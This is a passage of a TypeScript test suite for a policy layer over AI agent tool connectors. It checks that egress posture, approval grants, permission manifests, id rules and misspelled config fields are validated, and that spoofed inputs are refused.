// SPDX-License-Identifier: Apache-2.0
import { Agent } from '@mastra/core/agent';
import { resolveBackgroundConfig } from '@mastra/core/background-tasks';
import type { MastraModelConfig } from '@mastra/core/llm';
import { Mastra } from '@mastra/core/mastra';
import { RequestContext } from '@mastra/core/request-context';
import type { PublicSchema } from '@mastra/core/schema';
import { InMemoryStore } from '@mastra/core/storage';
import { createTool, type ToolExecutionContext } from '@mastra/core/tools';
import { describe, expect, it, vi } from 'vitest';
import { z } from 'zod';
import { z as z3 } from 'zod/v3';

import { AGENT_AUDIT_CONTEXT_KEY, AuditLogger } from '../audit/index.js';
import { registerSafeAuditError } from '../audit/safe-error.js';
import {
  crossWorkflowIsolation,
  ISOLATION_SCOPE_CONTEXT_KEY,
  tenantIsolation,
  WORKFLOW_SCOPE_CONTEXT_KEY,
  type WritePermissionsPolicy,
} from '../policy-engine/index.js';
import {
  ACTOR_CONTEXT_KEY,
  type Actor,
  PRINCIPAL_PERMISSIONS_CONTEXT_KEY,
} from '../rbac/index.js';
import { ATOMIC_LEGACY_IDEMPOTENCY_MIGRATION } from './idempotency-migration.js';
import {
  type AtomicIdempotencyStore,
  CONNECTOR_EXECUTION_CONTEXT_KEY,
  CONNECTOR_GRANTS_CONTEXT_KEY,
  type Connector,
  type ConnectorConfig,
  ConnectorEvaluatorError,
  ConnectorInvocationError,
  type ConnectorInvocationOptions,
  type ConnectorPolicies,
  ConnectorPolicyError,
  ConnectorStoreError,
  ConnectorValidationError,
  connectorEgressPosture,
  connectorManifest,
  createConnector as createConnectorBase,
  D1IdempotencyStore,
  DRY_RUN_CONTEXT_KEY,
  IDEMPOTENCY_KEY_CONTEXT_KEY,
  type IdempotencyRecord,
  type IdempotencyReservation,
  type IdempotencyStore,
  InMemoryIdempotencyStore,
  InMemoryRateLimitStore,
  invokeConnector,
  migrateLegacyConnectorIdempotency,
  type PermissionManifest,
  type SingleTenantConnectorPoliciesOptions,
  singleTenantConnectorPolicies,
} from './index.js';
import { replaceConnectorInvocation } from './invocation-registry.js';

// Builds a connector in the post-migration state; call createConnectorBase
// directly where absence of the explicit acknowledgement and atomic inspect()
// capability must remain visible.
function createConnector<TInput = unknown, TOutput = unknown>(
  config: ConnectorConfig<TInput, TOutput>,
) {
  const policies = config.policies;
  const store = policies?.idempotencyStore;
  const inspectableStore =
    store &&
    'reserve' in store &&
    typeof store.reserve === 'function' &&
    !('inspect' in store)
      ? { ...store, inspect: () => ({ state: 'absent' as const }) }
      : store;
  return createConnectorBase({
    ...config,
    ...(policies === undefined
      ? {}
      : {
          policies: {
            ...policies,
            ...(inspectableStore === undefined
              ? {}
              : { idempotencyStore: inspectableStore }),
            ...(store === undefined
              ? {}
              : {
                  idempotencyKeyMigration:
                    policies.idempotencyKeyMigration ??
                    ('legacy-writers-drained' as const),
                }),
          },
        }),
  });
}

function standardStringSchema(
  validate: (
    value: unknown,
  ) =>
    | { value: string }
    | { issues: readonly { message: string }[] }
    | Promise<{ value: string } | { issues: readonly { message: string }[] }>,
): PublicSchema<string> {
  return {
    '~standard': {
      version: 1,
      vendor: 'breakwater-test',
      validate,
      jsonSchema: {
        input: () => ({ type: 'string' }),
        output: () => ({ type: 'string' }),
      },
    },
  };
}

function makeContext(
  options: {
    actor?: Actor;
    approved?: readonly string[];
    idempotencyKey?: string;
    agent?: boolean;
    dryRun?: boolean;
    principalPermissions?: unknown;
    auditContext?: unknown;
  } = {},
): ToolExecutionContext {
  const requestContext = new RequestContext();
  if (options.actor) requestContext.set(ACTOR_CONTEXT_KEY, options.actor);
  if (options.principalPermissions !== undefined) {
    requestContext.set(
      PRINCIPAL_PERMISSIONS_CONTEXT_KEY,
      options.principalPermissions,
    );
  }
  if (options.auditContext !== undefined) {
    requestContext.set(AGENT_AUDIT_CONTEXT_KEY, options.auditContext);
  }
  if (options.approved) {
    requestContext.set(WORKFLOW_SCOPE_CONTEXT_KEY, 'workflow-1');
    requestContext.set('runId', 'run-1');
    requestContext.set(CONNECTOR_EXECUTION_CONTEXT_KEY, {
      kind: 'resume',
      workflowId: 'workflow-1',
      runId: 'run-1',
      suspension: {
        stepPath: ['gate'],
        suspendedAt: 1_000,
      },
    });
    requestContext.set(
      CONNECTOR_GRANTS_CONTEXT_KEY,
      options.approved.map((connectorId) =>
        options.agent
          ? {
              scope: 'tool-call',
              connectorId,
              workflowId: 'workflow-1',
              runId: 'run-1',
              suspension: {
                stepPath: ['gate'],
                suspendedAt: 1_000,
              },
              toolCallId: 'call-1',
            }
          : {
              scope: 'suspension',
              connectorId,
              workflowId: 'workflow-1',
              runId: 'run-1',
              suspension: {
                stepPath: ['gate'],
                suspendedAt: 1_000,
              },
            },
      ),
    );
  }
  if (options.idempotencyKey) {
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, options.idempotencyKey);
  }
  if (options.dryRun) {
    requestContext.set(DRY_RUN_CONTEXT_KEY, true);
  }
  const context = { requestContext } as unknown as ToolExecutionContext;
  if (options.agent) {
    // Shape-only stand-in for an agent-run execution context. Its presence
    // must NOT bypass any gate — agent contexts are forwardable into nested
    // and direct calls, so they prove nothing about approval.
    (context as { agent?: unknown }).agent = {
      agentId: 'agent-1',
      toolCallId: 'call-1',
      messages: [],
      suspend: async () => {},
    };
  }
  return context;
}

function makeToolCallGrantContext(
  options: {
    connectorId?: string;
    grantWorkflowId?: string;
    grantRunId?: string;
    grantIsolationScope?: string;
    grantStepPath?: readonly string[];
    grantSuspendedAt?: number;
    grantResumeCount?: number;
    grantToolCallId?: string;
    executionWorkflowId?: string;
    executionRunId?: string;
    executionIsolationScope?: string;
    executionStepPath?: readonly string[];
    executionSuspendedAt?: number;
    executionResumeCount?: number;
    workflowScope?: string;
    requestRunId?: string;
    requestIsolationScope?: string;
    agentToolCallId?: string;
    grants?: unknown;
    legacyGrant?: unknown;
  } = {},
): ToolExecutionContext {
  const requestContext = new RequestContext();
  requestContext.set(
    WORKFLOW_SCOPE_CONTEXT_KEY,
    options.workflowScope ?? 'workflow-1',
  );
  requestContext.set('runId', options.requestRunId ?? 'tenant_run-1');
  requestContext.set(
    ISOLATION_SCOPE_CONTEXT_KEY,
    options.requestIsolationScope ?? 'tenant',
  );
  requestContext.set(CONNECTOR_EXECUTION_CONTEXT_KEY, {
    kind: 'resume',
    workflowId: options.executionWorkflowId ?? 'workflow-1',
    runId: options.executionRunId ?? 'tenant_run-1',
    isolationScope: options.executionIsolationScope ?? 'tenant',
    suspension: {
      stepPath: options.executionStepPath ?? ['gate'],
      suspendedAt: options.executionSuspendedAt ?? 1_000,
      resumeCount: options.executionResumeCount ?? 2,
    },
  });
  requestContext.set(
    CONNECTOR_GRANTS_CONTEXT_KEY,
    options.grants ?? [
      {
        scope: 'tool-call',
        connectorId: options.connectorId ?? 'salesforce.createContact',
        workflowId: options.grantWorkflowId ?? 'workflow-1',
        runId: options.grantRunId ?? 'tenant_run-1',
        isolationScope: options.grantIsolationScope ?? 'tenant',
        suspension: {
          stepPath: options.grantStepPath ?? ['gate'],
          suspendedAt: options.grantSuspendedAt ?? 1_000,
          resumeCount: options.grantResumeCount ?? 2,
        },
        toolCallId: options.grantToolCallId ?? 'call-1',
      },
    ],
  );
  if (options.legacyGrant !== undefined) {
    requestContext.set('breakwater.approvedConnectors', options.legacyGrant);
  }
  return {
    requestContext,
    agent: {
      agentId: 'agent-1',
      toolCallId: options.agentToolCallId ?? 'call-1',
      messages: [],
      suspend: async () => {},
    },
  } as unknown as ToolExecutionContext;
}

// Structural: connectors infer different TOutput per test, and Tool<...>
// instantiations don't cross-assign cleanly.
async function run<TInput>(
  tool: {
    execute?: (
      inputData: TInput,
      context: ToolExecutionContext,
    ) => Promise<unknown>;
  },
  toolInput: TInput,
  context: ToolExecutionContext = makeContext(),
): Promise<unknown> {
  if (!tool.execute) throw new Error('tool has no execute');
  return tool.execute(toolInput, context);
}

// Invokes tool.execute with the context argument omitted entirely — the
// bare-call path where Mastra's Tool wrapper backfills an empty context.
function bareRun(
  tool: { execute?: unknown },
  value: unknown,
): Promise<unknown> {
  const execute = tool.execute as (input: unknown) => Promise<unknown>;
  return execute(value);
}

const input = { email: 'ada@example.com' };
const PRIVATE_BACKEND_SENTINEL = 'private-backend-sentinel-4a78e093';

function exposedErrorText(error: unknown): string {
  if (typeof error !== 'object' || error === null) return String(error);
  return Reflect.ownKeys(error)
    .map((key) => {
      const value = Object.getOwnPropertyDescriptor(error, key)?.value;
      if (typeof value === 'string') return value;
      try {
        return JSON.stringify(value);
      } catch {
        return String(value);
      }
    })
    .join('\n');
}

function makeConnector(
  overrides: Partial<Parameters<typeof createConnector>[0]> = {},
) {
  const execute = vi.fn(async () => ({ ok: true }));
  const tool = createConnector({
    id: 'salesforce.createContact',
    description: 'Create a Salesforce contact',
    inputSchema: z.object({ email: z.string() }),
    execute,
    permissions: { sideEffect: 'write' },
    ...overrides,
  });
  return { tool, execute };
}

const matchesEveryHost = {
  startsWith: () => true,
  slice: () => '',
  toString: () => 'x',
};
const stringMethodsEntry = {
  toString: () => 'api.vendor.example',
  toLowerCase: () => ({ replace: () => matchesEveryHost }),
};

function egressWith(entry: unknown): unknown[] {
  return ['api.vendor.example', entry];
}

function egressWithHole(): unknown[] {
  const egress: unknown[] = ['api.vendor.example'];
  egress.length = 2;
  return egress;
}

const nonStringEgressEntries: [string, () => unknown[], string][] = [
  ['null', () => egressWith(null), 'null'],
  ['undefined', () => egressWith(undefined), 'undefined'],
  ['a hole', egressWithHole, 'undefined'],
  ['a number', () => egressWith(123), 'number'],
  ['a Symbol', () => egressWith(Symbol('api.vendor.example')), 'symbol'],
  [
    'a String object',
    () => egressWith(new String('api.vendor.example')),
    'object',
  ],
  [
    'a plain object with toString',
    () => egressWith({ toString: () => 'api.vendor.example' }),
    'object',
  ],
  [
    'an object with its own string methods',
    () => egressWith(stringMethodsEntry),
    'object',
  ],
];

describe('connector egress posture', () => {
  it('carries a declared egressEnforcement onto the frozen manifest', () => {
    // #given
    for (const egressEnforcement of ['enforced', 'declaration-only'] as const) {
      const permissions = { sideEffect: 'read' as const, egressEnforcement };
      // #when
      const { tool } = makeConnector({ permissions });
      const manifest = connectorManifest(tool);
      // #then
      expect(manifest).toEqual({ ...permissions, egress: [] });
      expect(Object.isFrozen(manifest)).toBe(true);
      expect(manifest).not.toBe(permissions);
    }
  });

  it('leaves egressEnforcement absent from the manifest when it is not declared', () => {
    // #given / #when
    const { tool } = makeConnector({ permissions: { sideEffect: 'read' } });
    // #then
    expect(connectorManifest(tool)).toEqual({ sideEffect: 'read', egress: [] });
    expect(connectorManifest(tool)).not.toHaveProperty('egressEnforcement');
  });

  it.each([
    ['a string', 'localhost'],
    ['a Set', new Set(['api.vendor.example'])],
  ])('refuses %s as egress at construction', (_label, egress) => {
    // #given
    const permissions = {
      sideEffect: 'read',
      egress,
    } as unknown as ConnectorConfig['permissions'];
    // #when / #then
    expect(() => makeConnector({ permissions })).toThrow(TypeError);
    expect(() => makeConnector({ permissions })).toThrow(
      'connector salesforce.createContact: permissions.egress must be an array',
    );
  });

  it('registers a null egress as a frozen empty list', () => {
    // #given
    const permissions = {
      sideEffect: 'read',
      egress: null,
    } as unknown as ConnectorConfig['permissions'];
    // #when
    const { tool } = makeConnector({ permissions });
    // #then
    expect(connectorManifest(tool)).toEqual({ sideEffect: 'read', egress: [] });
    expect(Object.isFrozen(connectorManifest(tool)?.egress)).toBe(true);
  });

  it.each(
    nonStringEgressEntries,
  )('refuses %s as an egress entry at construction', (_label, egress, got) => {
    // #given
    const permissions = {
      sideEffect: 'read',
      egress: egress(),
    } as unknown as ConnectorConfig['permissions'];
    // #when / #then
    expect(() => makeConnector({ permissions })).toThrow(
      new TypeError(
        `connector salesforce.createContact: permissions.egress entry 1 must be a string (got ${got})`,
      ),
    );
  });

  it('resolves an undeclared posture to declaration-only', () => {
    // #given / #when
    const { tool } = makeConnector({ permissions: { sideEffect: 'read' } });
    // #then
    expect(connectorEgressPosture(tool)).toBe('declaration-only');
  });

  it('resolves a declared enforced posture to enforced', () => {
    // #given / #when
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', egressEnforcement: 'enforced' },
    });
    // #then
    expect(connectorEgressPosture(tool)).toBe('enforced');
  });

  it('returns undefined for a tool createConnector did not build', () => {
    // #given
    const tool = createTool({
      id: 'plain.read',
      description: 'Read without a connector manifest',
      execute: async () => ({ ok: true }),
    });
    // #when / #then
    expect(connectorEgressPosture(tool)).toBeUndefined();
    expect(connectorEgressPosture({})).toBeUndefined();
  });

  it('refuses an egressEnforcement value outside the posture literals at construction', () => {
    // #given
    for (const value of ['Enforced', '', null, true, false, 0, {}, []]) {
      const permissions = {
        sideEffect: 'read',
        egressEnforcement: value,
      } as unknown as ConnectorConfig['permissions'];
      // #when / #then
      expect(() => makeConnector({ permissions })).toThrow(TypeError);
      expect(() => makeConnector({ permissions })).toThrow(
        "permissions.egressEnforcement must be 'enforced' or 'declaration-only'",
      );
    }
  });

  it('refuses construction when requireEgressEnforcement meets an undeclared posture', () => {
    // #given
    const config = {
      permissions: { sideEffect: 'read' as const },
      policies: { requireEgressEnforcement: true as const },
    };
    // #when / #then
    expect(() => makeConnector(config)).toThrow(TypeError);
    expect(() => makeConnector(config)).toThrow(/requireEgressEnforcement/);
  });

  it('refuses construction when requireEgressEnforcement meets declaration-only', () => {
    // #given
    const config = {
      permissions: {
        sideEffect: 'read' as const,
        egressEnforcement: 'declaration-only' as const,
      },
      policies: { requireEgressEnforcement: true as const },
    };
    // #when / #then
    expect(() => makeConnector(config)).toThrow(TypeError);
    expect(() => makeConnector(config)).toThrow(/requireEgressEnforcement/);
  });

  it('admits construction when requireEgressEnforcement meets an enforced posture', () => {
    // #given / #when
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', egressEnforcement: 'enforced' },
      policies: { requireEgressEnforcement: true },
    });
    // #then
    expect(connectorEgressPosture(tool)).toBe('enforced');
  });

  it('admits a declaration-only connector when the deployment sets no posture requirement', () => {
    // #given / #when
    const { tool } = makeConnector({
      permissions: {
        sideEffect: 'read',
        egressEnforcement: 'declaration-only',
      },
    });
    // #then
    expect(connectorEgressPosture(tool)).toBe('declaration-only');
  });

  it('gates a manifest declaring egress hosts on its posture, not on the hosts', () => {
    // #given
    const egress = ['api.example.com'];
    const policies = { requireEgressEnforcement: true as const };
    // #when / #then — the same declared hosts, refused under 'declaration-only'
    // and admitted under 'enforced'.
    expect(() =>
      makeConnector({
        permissions: {
          sideEffect: 'read',
          egress,
          egressEnforcement: 'declaration-only',
        },
        policies,
      }),
    ).toThrow(/requireEgressEnforcement/);
    const { tool } = makeConnector({
      permissions: {
        sideEffect: 'read',
        egress,
        egressEnforcement: 'enforced',
      },
      policies,
    });
    expect(connectorEgressPosture(tool)).toBe('enforced');
    expect(connectorManifest(tool)?.egress).toEqual(egress);
  });

  it('audits the posture connectorEgressPosture reads back', async () => {
    // #given
    for (const declared of [
      undefined,
      'enforced',
      'declaration-only',
    ] as const) {
      const audit = new AuditLogger();
      const { tool } = makeConnector({
        permissions: {
          sideEffect: 'read',
          ...(declared === undefined ? {} : { egressEnforcement: declared }),
        },
        policies: { audit },
      });
      // #when
      await expect(run(tool, input)).resolves.toEqual({ ok: true });
      // #then
      expect(audit.events()[0]?.detail).toMatchObject({
        egressEnforcement: connectorEgressPosture(tool),
      });
    }
  });

  it('records the resolved posture on an allowed connector decision', async () => {
    // #given
    for (const egressEnforcement of [
      undefined,
      'enforced',
      'declaration-only',
    ] as const) {
      const audit = new AuditLogger();
      const permissions = {
        sideEffect: 'read' as const,
        ...(egressEnforcement === undefined ? {} : { egressEnforcement }),
      };
      const { tool } = makeConnector({ permissions, policies: { audit } });
      const error = registerSafeAuditError(new Error('private failure'), {
        reason: 'registered failure',
        detail: {
          egressEnforcement:
            egressEnforcement === 'enforced' ? 'declaration-only' : 'enforced',
        },
      });
      const failing = makeConnector({
        permissions,
        policies: { audit },
        execute: async () => {
          throw error;
        },
      }).tool;
      // #when
      await expect(run(tool, input)).resolves.toEqual({ ok: true });
      await expect(run(failing, input)).rejects.toBe(error);
      // #then
      expect(audit.events()).toMatchObject([
        {
          decision: 'allowed',
          decisionCode: 'CONNECTOR_ALLOWED',
          detail: {
            egressEnforcement: egressEnforcement ?? 'declaration-only',
          },
        },
        {
          decision: 'error',
          reason: 'registered failure',
          detail: {
            stage: 'execute',
            egressEnforcement: egressEnforcement ?? 'declaration-only',
          },
        },
      ]);
    }
  });

  it('records the resolved posture on a denied connector decision', async () => {
    // #given
    for (const egressEnforcement of [
      undefined,
      'enforced',
      'declaration-only',
    ] as const) {
      const audit = new AuditLogger();
      const { tool, execute } = makeConnector({
        permissions: {
          sideEffect: 'write',
          requiresApproval: true,
          ...(egressEnforcement === undefined ? {} : { egressEnforcement }),
        },
        policies: { audit },
      });
      // #when
      await expect(run(tool, input)).rejects.toBeInstanceOf(
        ConnectorPolicyError,
      );
      // #then
      expect(execute).not.toHaveBeenCalled();
      expect(audit.events()).toMatchObject([
        {
          decision: 'denied',
          decisionCode: 'APPROVAL_GRANT_MISSING',
          detail: {
            egressEnforcement: egressEnforcement ?? 'declaration-only',
          },
        },
      ]);
    }
  });
});

describe('connector id validation', () => {
  it("rejects an id containing ':' because the rate-budget tuple needs a colon-free final component", () => {
    // #given / #when
    let error: unknown;
    try {
      makeConnector({ id: 'tenant:createContact' });
    } catch (caught) {
      error = caught;
    }

    // #then
    expect(error).toBeInstanceOf(TypeError);
    const message = (error as TypeError).message;
    expect(message).toContain('tenant:createContact');
    expect(message).toContain('rate-limit');
  });

  it('constructs colon-free camelCase and dotted ids', () => {
    // #when / #then
    expect(() => makeConnector({ id: 'createContact' })).not.toThrow();
    expect(() => makeConnector({ id: 'agent-cli.claude-code' })).not.toThrow();
  });

  it.each([
    ['a space', 'crm assign', '"crm assign"'],
    ['a trailing space', 'crm.assign ', '"crm.assign "'],
    ['a newline', 'crm\nassign', '"crm\\nassign"'],
    ['a line separator', 'crm assign', '"crm assign"'],
    ['a no-break space', 'crm assign', '"crm assign"'],
    ['a zero-width space', 'crm​assign', '"crm​assign"'],
    ['a byte-order mark', '﻿crm.assign', '"﻿crm.assign"'],
    ['a control character', 'crm\u0000assign', '"crm\\u0000assign"'],
  ])('refuses an id containing %s', (_label, id, quoted) => {
    // #when / #then — no approval pattern can carry the character
    expect(() => makeConnector({ id })).toThrow(
      new TypeError(
        `connector id ${quoted} must not contain whitespace or a control or format character, which an approval pattern cannot contain`,
      ),
    );
  });

  it.each<[string, unknown, string]>([
    ['an empty string', '', '""'],
    ['a number', 42, 'number'],
    ['undefined', undefined, 'undefined'],
    ['a String object', new String('crm.assign'), 'object'],
  ])('refuses %s as an id before any other use of it', (_label, id, got) => {
    // #when / #then
    expect(() => makeConnector({ id: id as string })).toThrow(
      new TypeError(`connector id must be a non-empty string (got ${got})`),
    );
  });
});

describe('connector construction checks', () => {
  it.each<[string, unknown, string]>([
    ['a mistyped side effect', 'Destructive', '"Destructive"'],
    ['a missing side effect', undefined, 'undefined'],
    ['a String object', new String('write'), 'object'],
  ])('refuses %s', (_label, sideEffect, got) => {
    // #when / #then — an unknown side effect would skip the destructive
    // approval default
    expect(() =>
      makeConnector({
        permissions: { sideEffect: sideEffect as 'write' },
      }),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: permissions.sideEffect must be 'read', 'write', 'destructive' or 'idempotent' (got ${got})`,
      ),
    );
  });

  it.each<[string, unknown, string]>([
    ["the string 'false'", 'false', '"false"'],
    ['the number 1', 1, 'number'],
    ['null', null, 'null'],
  ])('refuses %s as permissions.background on a read connector', (_label, background, got) => {
    // #when / #then — a truthy non-boolean would read as an opt-in
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'read', background: background as boolean },
      }),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: permissions.background must be a boolean when provided (got ${got})`,
      ),
    );
  });

  it.each<[string, unknown, string]>([
    [
      'an unknown writePermissions field',
      { requireAproval: ['salesforce.*'] },
      'connector salesforce.createContact: policies.writePermissions has unknown field "requireAproval" (valid fields: requireApproval, destructiveRequiresApproval)',
    ],
    [
      'an approval pattern with a trailing space',
      { requireApproval: ['salesforce.* '] },
      `connector salesforce.createContact: policies.writePermissions.requireApproval entry 0 must be a non-empty string without ':', whitespace, or a control or format character (got "salesforce.* ")`,
    ],
    [
      'an approval pattern object with its own split',
      { requireApproval: [{ split: () => [] }] },
      `connector salesforce.createContact: policies.writePermissions.requireApproval entry 0 must be a non-empty string without ':', whitespace, or a control or format character (got object)`,
    ],
    [
      'a string approval list',
      { requireApproval: 'salesforce.*' },
      'connector salesforce.createContact: policies.writePermissions.requireApproval must be an array',
    ],
    [
      'a string destructiveRequiresApproval',
      { destructiveRequiresApproval: 'false' },
      'connector salesforce.createContact: policies.writePermissions.destructiveRequiresApproval must be a boolean (got "false")',
    ],
  ])('refuses %s', (_label, writePermissions, message) => {
    // #when / #then
    expect(() =>
      makeConnector({
        policies: {
          writePermissions: writePermissions as WritePermissionsPolicy,
        },
      }),
    ).toThrow(new TypeError(message));
  });

  it('requires approval from the pattern list read by index', async () => {
    // #given — own methods and iterator answer that no pattern matches
    const requireApproval = Object.assign(['salesforce.*'], {
      some: () => false,
      includes: () => false,
      map: () => [],
      [Symbol.iterator]: function* () {},
    });
    const { tool, execute } = makeConnector({
      policies: { writePermissions: { requireApproval } },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toMatchObject({ code: 'APPROVAL_GRANT_MISSING' });
    expect(execute).not.toHaveBeenCalled();
  });

  it('requires the permissions it read by index', async () => {
    // #given — a copy taken through the own iterator would register no
    // requirement
    const requiredPermissions = Object.assign(['contacts.write'], {
      some: () => false,
      includes: () => false,
      map: () => [],
      [Symbol.iterator]: function* () {},
    });
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'read', requiredPermissions },
    });
    // #when
    const failure = await run(
      tool,
      input,
      makeContext({
        principalPermissions: { permissions: [], policyVersion: 'v1' },
      }),
    ).catch((error: unknown) => error);
    // #then
    expect(failure).toMatchObject({ code: 'PERMISSION_MISSING' });
    expect(execute).not.toHaveBeenCalled();
    expect(connectorManifest(tool)?.requiredPermissions).toEqual([
      'contacts.write',
    ]);
  });
});

const MANIFEST_FIELDS =
  'sideEffect, egress, egressEnforcement, idempotencyKey, requiresApproval, dryRun, rateLimit, background, requiredPermissions';
const CONFIG_FIELDS =
  'id, description, inputSchema, outputSchema, execute, dryRunExecute, permissions, policies';
const POLICY_FIELDS =
  'networkEgress, idempotencyKeyMigration, writePermissions, evaluators, idempotencyStore, rateLimitStore, rateLimitStoreFailure, audit, fetch, credentialHeaders, requireEgressEnforcement';

describe('connector unknown fields', () => {
  it.each<[string, string, unknown]>([
    ['requiresApproval', 'requireApproval', true],
    ['requiredPermissions', 'requiredPermission', ['contacts.write']],
    ['rateLimit', 'ratelimit', '1/min'],
    ['idempotencyKey', 'idempotencykey', true],
    ['egress', 'egres', ['api.other.com']],
  ])('refuses permissions.%s misspelled as %s', (_field, key, value) => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', [key]: value } as never,
      }),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: permissions has unknown field ${JSON.stringify(key)} (valid fields: ${MANIFEST_FIELDS})`,
      ),
    );
  });

  it('still requires approval under the correctly spelled requiresApproval', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', requiresApproval: true },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toMatchObject({ code: 'APPROVAL_GRANT_MISSING' });
    expect(execute).not.toHaveBeenCalled();
  });

  it.each<[string, string]>([
    ['policies', 'policy'],
    ['inputSchema', 'inputschema'],
  ])('refuses config.%s misspelled as %s', (_field, key) => {
    // #when / #then
    expect(() =>
      createConnectorBase({
        ...connectorConfig(),
        [key]: {},
      } as ConnectorConfig),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: config has unknown field ${JSON.stringify(key)} (valid fields: ${CONFIG_FIELDS})`,
      ),
    );
  });

  it.each<[string, string, unknown]>([
    [
      'networkEgress',
      'networkegress',
      { allowedDomains: ['api.salesforce.com'] },
    ],
    ['writePermissions', 'writePermission', { requireApproval: ['crm.*'] }],
    ['evaluators', 'evaluator', [tenantIsolation()]],
    ['requireEgressEnforcement', 'requireEgressEnforced', true],
    ['audit', 'auditLogger', new AuditLogger()],
  ])('refuses policies.%s misspelled as %s', (_field, key, value) => {
    // #when / #then
    expect(() =>
      createConnectorBase(
        connectorConfig({ policies: { [key]: value } as ConnectorPolicies }),
      ),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: policies has unknown field ${JSON.stringify(key)} (valid fields: ${POLICY_FIELDS})`,
      ),
    );
  });

  it('still runs the correctly spelled policies.evaluators', async () => {
    // #given
    const { tool, execute } = makeConnector({
      policies: { evaluators: [tenantIsolation()] },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toMatchObject({ code: 'ISOLATION_SCOPE_MISSING' });
    expect(execute).not.toHaveBeenCalled();
  });

  it('constructs with every declared config, permissions and policies field', () => {
    // #given — the Required types fail to compile while a declared field is
    // missing here
    const permissions: Required<PermissionManifest> = {
      sideEffect: 'read',
      egress: ['api.salesforce.com'],
      egressEnforcement: 'enforced',
      idempotencyKey: true,
      requiresApproval: false,
      dryRun: true,
      rateLimit: '10/min',
      background: false,
      requiredPermissions: ['contacts.read'],
    };
    const policies: Required<ConnectorPolicies> = {
      networkEgress: { allowedDomains: ['api.salesforce.com'] },
      idempotencyKeyMigration: 'legacy-writers-drained',
      writePermissions: { requireApproval: ['salesforce.*'] },
      evaluators: [tenantIsolation()],
      idempotencyStore: new InMemoryIdempotencyStore(),
      rateLimitStore: new InMemoryRateLimitStore(),
      rateLimitStoreFailure: 'deny',
      audit: new AuditLogger(),
      fetch: async () => new Response(null),
      credentialHeaders: ['X-API-Key'],
      requireEgressEnforcement: true,
    };
    const config: Required<ConnectorConfig> = {
      id: 'salesforce.getContact',
      description: 'Read a Salesforce contact',
      inputSchema: z.object({ email: z.string() }),
      outputSchema: z.object({ ok: z.boolean() }),
      execute: async () => ({ ok: true }),
      dryRunExecute: async () => ({ ok: true }),
      permissions,
      policies,
    };
    // #when / #then
    expect(connectorManifest(createConnectorBase(config))).toMatchObject({
      sideEffect: 'read',
      requiresApproval: false,
    });
  });
});

describe('connector value types', () => {
  it.each<[string, unknown, string]>([
    ['an empty string', '', '""'],
    ['0', 0, 'number'],
    ['NaN', Number.NaN, 'number'],
    ["the string 'false'", 'false', '"false"'],
    ['null', null, 'null'],
  ])('refuses %s as permissions.requiresApproval', (_label, value, got) => {
    // #when / #then — a falsy non-boolean would read as no approval
    expect(() =>
      makeConnector({
        permissions: {
          sideEffect: 'write',
          requiresApproval: value as boolean,
        },
      }),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: permissions.requiresApproval must be a boolean when provided (got ${got})`,
      ),
    );
  });

  it.each<[string, unknown, string]>([
    ['dryRun', 'true', '"true"'],
    ['idempotencyKey', 1, 'number'],
  ])('refuses a non-boolean permissions.%s', (field, value, got) => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', [field]: value },
      }),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: permissions.${field} must be a boolean when provided (got ${got})`,
      ),
    );
  });

  it.each<[string, unknown, string]>([
    ['a string', 'x', '"x"'],
    ['an empty string', '', '""'],
    ['a number', 5, 'number'],
    ['0', 0, 'number'],
    ['true', true, 'boolean'],
    ['false', false, 'boolean'],
    ['a list', [], 'an array'],
  ])('refuses %s as config.policies', (_label, policies, got) => {
    // #when / #then — a scalar used to run the connector ungated
    expect(() =>
      createConnectorBase(
        connectorConfig({ policies: policies as ConnectorPolicies }),
      ),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: policies must be an object (got ${got})`,
      ),
    );
  });

  it.each<[string, unknown, string]>([
    ['an empty string', '', '""'],
    ['0', 0, 'number'],
    ['false', false, 'boolean'],
    ['a string', 'x', '"x"'],
    ['a list', [], 'an array'],
  ])('refuses %s as policies.networkEgress', (_label, networkEgress, got) => {
    // #when / #then — a falsy value used to drop the organization egress gate
    expect(() =>
      createConnectorBase(
        connectorConfig({
          policies: {
            networkEgress: networkEgress as ConnectorPolicies['networkEgress'],
          },
        }),
      ),
    ).toThrow(
      new TypeError(
        `connector salesforce.createContact: policies.networkEgress must be an object (got ${got})`,
      ),
    );
  });

  it('still denies an undeclared host under an object policies.networkEgress', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'read',
        egressEnforcement: 'declaration-only',
        egress: ['api.other.com'],
      },
      policies: { networkEgress: { allowedDomains: ['api.example.com'] } },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toMatchObject({ code: 'EGRESS_HOST_NOT_ALLOWED_BY_ORG' });
    expect(execute).not.toHaveBeenCalled();
  });

  it.each<[string, unknown, string]>([
    [
      'an empty string, which used to run no gate',
      '',
      'connector salesforce.createContact: policies.evaluators must be an array',
    ],
    [
      'a plain object',
      {},
      'connector salesforce.createContact: policies.evaluators must be an array',
    ],
    [
      'an entry without a name',
      [{ evaluate: () => ({ allowed: true }) }],
      'connector salesforce.createContact: policies.evaluators entry 0 must be an evaluator with a string name and an evaluate function (got object)',
    ],
    [
      'a null entry',
      [null],
      'connector salesforce.createContact: policies.evaluators entry 0 must be an evaluator with a string name and an evaluate function (got null)',
    ],
    [
      'a string entry',
      ['tenant-isolation'],
